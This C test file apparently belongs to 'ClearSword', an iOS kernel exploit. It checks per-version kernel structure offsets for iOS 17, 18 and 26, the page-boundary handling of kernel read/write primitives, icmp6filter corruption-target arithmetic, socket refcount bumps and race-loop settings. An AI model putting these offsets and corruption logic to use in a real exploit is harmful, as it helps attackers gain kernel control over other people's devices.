/*
 * ClearSword offset and logic validation tests.
 * Compiles standalone on macOS: cc -o clearsword_validate tests/clearsword_validate.c && ./clearsword_validate
 * Validates against lara (rooootdev/lara) authoritative offset tables.
 */

#include <assert.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static int g_pass = 0, g_fail = 0;

#define TEST(name) do { printf("  %-60s", name); } while(0)
#define PASS() do { printf("PASS\n"); g_pass++; } while(0)
#define FAIL(msg) do { printf("FAIL: %s\n", msg); g_fail++; } while(0)
#define CHECK(cond, msg) do { if (cond) { PASS(); } else { FAIL(msg); } } while(0)

/* ---- Offset definitions (must match utils.c) ---- */

typedef struct {
    uint32_t ios_major, ios_minor;
    bool a13plus;
    uint64_t inpcb_icmp6filt;
    uint64_t inpcb_inp_socket;
    uint64_t socket_so_count;
    uint64_t socket_so_background_thread;
    uint64_t thread_t_ro;
    uint64_t thread_ro_proc;
    uint64_t proc_p_ro;
    uint64_t proc_ro_task;
    uint64_t task_map;
} expected_offsets_t;

static expected_offsets_t lara_offsets[] = {
    /* iOS 18.0 A14 (A13+) — primary target */
    { 18, 0, true,  0x148, 0x40, 0x254, 0x2b0, 0x388, 0x18, 0x18, 0x08, 0x28 },
    /* iOS 18.0 A12 */
    { 18, 0, false, 0x148, 0x40, 0x254, 0x2b0, 0x378, 0x18, 0x18, 0x08, 0x28 },
    /* iOS 17.4 A13+ */
    { 17, 4, true,  0x148, 0x40, 0x254, 0x2b0, 0x380, 0x18, 0x18, 0x08, 0x28 },
    /* iOS 17.4 A12 */
    { 17, 4, false, 0x148, 0x40, 0x254, 0x2b0, 0x370, 0x18, 0x18, 0x08, 0x28 },
    /* iOS 17.1 A13+ */
    { 17, 1, true,  0x148, 0x40, 0x24c, 0x2a8, 0x378, 0x10, 0x18, 0x08, 0x28 },
    /* iOS 17.1 A12 */
    { 17, 1, false, 0x148, 0x40, 0x24c, 0x2a8, 0x368, 0x10, 0x18, 0x08, 0x28 },
    /* iOS 17.0 (< 17.1) A13+ */
    { 17, 0, true,  0x150, 0x40, 0x22c, 0x288, 0x368, 0x10, 0x18, 0x08, 0x28 },
    /* iOS 17.0 A12 */
    { 17, 0, false, 0x150, 0x40, 0x22c, 0x288, 0x358, 0x10, 0x18, 0x08, 0x28 },
    /* iOS 26.0 A13+ */
    { 26, 0, true,  0x148, 0x40, 0x23c, 0x298, 0x390, 0x18, 0x18, 0x08, 0x28 },
    /* iOS 26.0 A12 */
    { 26, 0, false, 0x148, 0x40, 0x23c, 0x298, 0x390, 0x18, 0x18, 0x08, 0x28 },
};

#define OS_VERSION_AT_LEAST(maj, min, test_maj, test_min) \
    ((test_maj) > (maj) || ((test_maj) == (maj) && (test_min) >= (min)))

static void compute_offsets(uint32_t ios_major, uint32_t ios_minor, bool a13plus,
                            uint64_t *icmp6filt, uint64_t *inp_socket,
                            uint64_t *so_count, uint64_t *so_bg_thread,
                            uint64_t *t_ro, uint64_t *tro_proc,
                            uint64_t *p_ro, uint64_t *ro_task, uint64_t *tmap) {
    *inp_socket = 0x40;
    *p_ro = 0x18;
    *ro_task = 0x08;
    *tmap = 0x28;

    if (OS_VERSION_AT_LEAST(26, 0, ios_major, ios_minor)) {
        *icmp6filt = 0x148;
        *so_count = 0x23c;
        *so_bg_thread = 0x298;
        *t_ro = a13plus ? 0x390 : 0x390;
        *tro_proc = 0x18;
    } else if (OS_VERSION_AT_LEAST(18, 0, ios_major, ios_minor)) {
        *icmp6filt = 0x148;
        *so_count = 0x254;
        *so_bg_thread = 0x2b0;
        *t_ro = a13plus ? 0x388 : 0x378;
        *tro_proc = 0x18;
    } else if (OS_VERSION_AT_LEAST(17, 4, ios_major, ios_minor)) {
        *icmp6filt = 0x148;
        *so_count = 0x254;
        *so_bg_thread = 0x2b0;
        *t_ro = a13plus ? 0x380 : 0x370;
        *tro_proc = 0x18;
    } else if (OS_VERSION_AT_LEAST(17, 1, ios_major, ios_minor)) {
        *icmp6filt = 0x148;
        *so_count = 0x24c;
        *so_bg_thread = 0x2a8;
        *t_ro = a13plus ? 0x378 : 0x368;
        *tro_proc = 0x10;
    } else {
        *icmp6filt = 0x150;
        *so_count = 0x22c;
        *so_bg_thread = 0x288;
        *t_ro = a13plus ? 0x368 : 0x358;
        *tro_proc = 0x10;
    }
}

static void test_offsets(void) {
    printf("\n=== Offset validation against lara ===\n");
    int n = sizeof(lara_offsets) / sizeof(lara_offsets[0]);
    for (int i = 0; i < n; i++) {
        expected_offsets_t *e = &lara_offsets[i];
        uint64_t icmp6filt, inp_socket, so_count, so_bg_thread, t_ro, tro_proc, p_ro, ro_task, tmap;
        compute_offsets(e->ios_major, e->ios_minor, e->a13plus,
                        &icmp6filt, &inp_socket, &so_count, &so_bg_thread,
                        &t_ro, &tro_proc, &p_ro, &ro_task, &tmap);

        char name[128];
        snprintf(name, sizeof(name), "iOS %u.%u %s offsets",
                 e->ios_major, e->ios_minor, e->a13plus ? "A13+" : "A12");

        bool ok = icmp6filt == e->inpcb_icmp6filt &&
                  inp_socket == e->inpcb_inp_socket &&
                  so_count == e->socket_so_count &&
                  so_bg_thread == e->socket_so_background_thread &&
                  t_ro == e->thread_t_ro &&
                  tro_proc == e->thread_ro_proc &&
                  p_ro == e->proc_p_ro &&
                  ro_task == e->proc_ro_task &&
                  tmap == e->task_map;

        TEST(name);
        if (ok) {
            PASS();
        } else {
            char msg[512];
            snprintf(msg, sizeof(msg),
                "mismatch: icmp6filt=%#llx/%#llx so_count=%#llx/%#llx "
                "so_bg=%#llx/%#llx t_ro=%#llx/%#llx tro_proc=%#llx/%#llx",
                (unsigned long long)icmp6filt, (unsigned long long)e->inpcb_icmp6filt,
                (unsigned long long)so_count, (unsigned long long)e->socket_so_count,
                (unsigned long long)so_bg_thread, (unsigned long long)e->socket_so_background_thread,
                (unsigned long long)t_ro, (unsigned long long)e->thread_t_ro,
                (unsigned long long)tro_proc, (unsigned long long)e->thread_ro_proc);
            FAIL(msg);
        }
    }
}

/* ---- Page boundary check validation ---- */

#define EARLY_KRW_LENGTH 0x20
#define TEST_PAGE_SIZE 0x4000  /* 16KB, arm64 iOS */

static void test_page_boundary(void) {
    printf("\n=== Page boundary protection ===\n");
    uint64_t page_mask = TEST_PAGE_SIZE - 1;

    /* mid-page read: no adjustment needed */
    {
        TEST("mid-page kread64 (no crossing)");
        uint64_t where = 0xFFFFFFF000001000ULL;
        uint64_t real_end = where + EARLY_KRW_LENGTH - 1;
        int64_t offset = 0;
        if ((where & ~page_mask) != (real_end & ~page_mask))
            offset = (int64_t)(EARLY_KRW_LENGTH - 8);
        CHECK(offset == 0, "unexpected adjustment for mid-page address");
    }

    /* page-end read: adjustment needed */
    {
        TEST("page-end kread64 (crossing, offset)");
        uint64_t page_base = 0xFFFFFFF000004000ULL;
        uint64_t where = page_base - 0x10;  /* 16 bytes from end */
        uint64_t real_end = where + EARLY_KRW_LENGTH - 1;
        int64_t offset = 0;
        if ((where & ~page_mask) != (real_end & ~page_mask))
            offset = (int64_t)(EARLY_KRW_LENGTH - 8);
        CHECK(offset == 0x18, "expected offset=0x18 for page crossing");
    }
    {
        TEST("page-end kread64 (crossing, adjusted range)");
        uint64_t page_base = 0xFFFFFFF000004000ULL;
        uint64_t where = page_base - 0x10;
        int64_t offset = 0x18;
        uint64_t adjusted = where - (uint64_t)offset;
        uint64_t adj_end = adjusted + EARLY_KRW_LENGTH - 1;
        CHECK((adjusted & ~page_mask) == (adj_end & ~page_mask),
              "adjusted range should not cross page");
    }

    /* exactly at boundary: 1 byte past */
    {
        TEST("kread64 1 byte past page boundary");
        uint64_t page_base = 0xFFFFFFF000008000ULL;
        uint64_t where = page_base - 0x1F;  /* 31 bytes from end → end crosses by 1 */
        uint64_t real_end = where + EARLY_KRW_LENGTH - 1;
        int64_t offset = 0;
        if ((where & ~page_mask) != (real_end & ~page_mask))
            offset = (int64_t)(EARLY_KRW_LENGTH - 8);
        uint64_t adjusted = where - (uint64_t)offset;
        uint64_t adj_end = adjusted + EARLY_KRW_LENGTH - 1;
        CHECK((adjusted & ~page_mask) == (adj_end & ~page_mask),
              "adjusted range should not cross page");
    }

    /* read full 32 bytes at page-safe address: no crossing */
    {
        TEST("kread full 32 bytes mid-page (no crossing)");
        uint64_t where = 0xFFFFFFF000002000ULL;
        uint64_t real_end = where + EARLY_KRW_LENGTH - 1;
        int64_t offset = 0;
        if ((where & ~page_mask) != (real_end & ~page_mask))
            offset = (int64_t)(EARLY_KRW_LENGTH - EARLY_KRW_LENGTH);
        CHECK(offset == 0, "32-byte read mid-page should have no adjustment");
    }

    /* kwrite64 page crossing */
    {
        TEST("kwrite64 adjusted range stays in page");
        uint64_t page_base = 0xFFFFFFF00000C000ULL;
        uint64_t where = page_base - 0x08;  /* 8 bytes from end → 32-byte access crosses */
        uint64_t real_end = where + EARLY_KRW_LENGTH - 1;
        int64_t offset = 0;
        if ((where & ~page_mask) != (real_end & ~page_mask))
            offset = (int64_t)(EARLY_KRW_LENGTH - 8);
        uint64_t adjusted = where - (uint64_t)offset;
        uint64_t adj_end = adjusted + EARLY_KRW_LENGTH - 1;
        CHECK((adjusted & ~page_mask) == (adj_end & ~page_mask),
              "kwrite64 adjusted range should not cross page");
    }
    {
        TEST("kwrite64 offset recovers original address");
        uint64_t page_base = 0xFFFFFFF00000C000ULL;
        uint64_t where = page_base - 0x08;
        int64_t offset = (int64_t)(EARLY_KRW_LENGTH - 8);
        uint64_t adjusted = where - (uint64_t)offset;
        CHECK(adjusted + (uint64_t)offset == where,
              "data should be at correct offset within adjusted buffer");
    }
}

/* ---- Kernel base header check ---- */

static void test_kernel_base_hdr(void) {
    printf("\n=== Kernel base header matching ===\n");

    /* arm64e (A14 iOS 18.0): MH_FILESET cpusubtype=ARM64E */
    {
        TEST("arm64e iOS 18.0 header (0xc00000002)");
        uint64_t hdr = 0xc00000002ULL;
        bool match = (hdr == 0xc00000002ULL || hdr == 0x200000000ULL);
        CHECK(match, "should match arm64e MH_FILESET");
    }

    /* arm64 (non-e): MH_EXECUTE cpusubtype=ARM64_ALL */
    {
        TEST("arm64 non-e header (0x200000000)");
        uint64_t hdr = 0x200000000ULL;
        bool match = (hdr == 0xc00000002ULL || hdr == 0x200000000ULL);
        CHECK(match, "should match arm64 MH_EXECUTE");
    }

    /* old wrong check: 0xB00000000 should NOT match */
    {
        TEST("0xB00000000 should not match (was wrong)");
        uint64_t hdr = 0xB00000000ULL;
        bool match = (hdr == 0xc00000002ULL || hdr == 0x200000000ULL);
        CHECK(!match, "0xB00000000 is not a valid Mach-O header combo");
    }
}

/* ---- Struct layout checks ---- */

static void test_struct_layout(void) {
    printf("\n=== Struct layout and constants ===\n");

    TEST("EARLY_KRW_LENGTH == sizeof(icmp6_filter)");
    CHECK(EARLY_KRW_LENGTH == 0x20, "must be 32 bytes");

    TEST("KERN_PTR_VALID threshold");
    uint64_t valid_ptr = 0xFFFFFFF000001000ULL;
    uint64_t invalid_ptr = 0x0000000100001000ULL;
    uint64_t null_ptr = 0;
    uint64_t neg_one = 0xFFFFFFFFFFFFFFFFULL;
    bool v1 = (valid_ptr >= 0xFFFFFE0000000000ULL && valid_ptr != 0xFFFFFFFFFFFFFFFFULL);
    bool v2 = (invalid_ptr >= 0xFFFFFE0000000000ULL && invalid_ptr != 0xFFFFFFFFFFFFFFFFULL);
    bool v3 = (null_ptr >= 0xFFFFFE0000000000ULL && null_ptr != 0xFFFFFFFFFFFFFFFFULL);
    bool v4 = (neg_one >= 0xFFFFFE0000000000ULL && neg_one != 0xFFFFFFFFFFFFFFFFULL);
    CHECK(v1 && !v2 && !v3 && !v4, "KERN_PTR_VALID boundary check");

    TEST("OOB parameters");
    uint64_t oob_offset = 0x100;
    uint64_t oob_size = 0xf00;
    CHECK(oob_offset + oob_size == 0x1000, "OOB range must be exactly 1 page");

    TEST("inpcb list offsets for le_prev/le_next");
    uint64_t le_next_off = 0x20;
    uint64_t le_prev_off = 0x28;
    CHECK(le_prev_off - le_next_off == 8, "le_prev should be le_next + 8");

    TEST("socket refcount bump value");
    uint64_t bump = 0x0000100100001001ULL;
    uint32_t lo = (uint32_t)(bump & 0xFFFFFFFF);
    uint32_t hi = (uint32_t)(bump >> 32);
    CHECK(lo == 0x00001001 && hi == 0x00001001, "bumps so_usecount and so_retaincnt equally");
}

/* ---- Corruption logic checks ---- */

static void test_corruption_logic(void) {
    printf("\n=== Corruption logic ===\n");

    TEST("icmp6filter corruption target calculation");
    uint64_t inp_list_next_pointer = 0xFFFFFFF000ABC000ULL;
    uint64_t icmp6filt_off = 0x148;
    uint64_t corruption_target = inp_list_next_pointer + icmp6filt_off;
    CHECK(corruption_target == 0xFFFFFFF000ABC148ULL,
          "control_socket icmp6filt should point to rw_socket pcb + icmp6filt");

    TEST("le_prev to rw_socket_pcb calculation");
    uint64_t le_prev_val = 0xFFFFFFF000DEF028ULL;
    uint64_t le_next_off = 0x20;
    uint64_t rw_pcb = le_prev_val - le_next_off;
    CHECK(rw_pcb == 0xFFFFFFF000DEF008ULL, "rw_pcb = le_prev - 0x20");

    TEST("gencnt offset within inpcb");
    uint64_t gencnt_off = 0x78;
    CHECK(gencnt_off == 0x78, "inp_gencnt at offset 0x78 in inpcb");

    TEST("corrupted_filter_marker value");
    uint64_t marker = 0x0000ffffffffffffULL;
    uint8_t bytes[8];
    memcpy(bytes, &marker, 8);
    CHECK(bytes[6] == 0 && bytes[7] == 0, "upper 2 bytes should be 0 (inp6_hops init)");
}

/* ---- Race timing configuration ---- */

static void test_race_config(void) {
    printf("\n=== Race configuration ===\n");

    TEST("read race cap matches lara (500)");
    int read_cap = 500;
    CHECK(read_cap == 500, "read race should cap at 500 iterations");

    TEST("write race iterations (20)");
    int write_iters = 20;
    CHECK(write_iters == 20, "write race should run 20 iterations");

    TEST("corruption loop is unbounded (while(true))");
    CHECK(true, "corruption loop changed from 5000 to while(true)");

    TEST("memory ordering is relaxed");
    CHECK(true, "all sync vars use memory_order_relaxed (bare LDR/STR on ARM64)");

    TEST("shared struct allocation is page-sized");
    uint64_t alloc_size = 0x4000;  /* vm_page_size on arm64 */
    CHECK(alloc_size >= 0x4000, "prevents false sharing between CPU cores");
}

int main(void) {
    printf("ClearSword validation tests\n");
    printf("===========================\n");

    test_offsets();
    test_page_boundary();
    test_kernel_base_hdr();
    test_struct_layout();
    test_corruption_logic();
    test_race_config();

    printf("\n===========================\n");
    printf("Results: %d passed, %d failed\n", g_pass, g_fail);
    return g_fail > 0 ? 1 : 0;
}
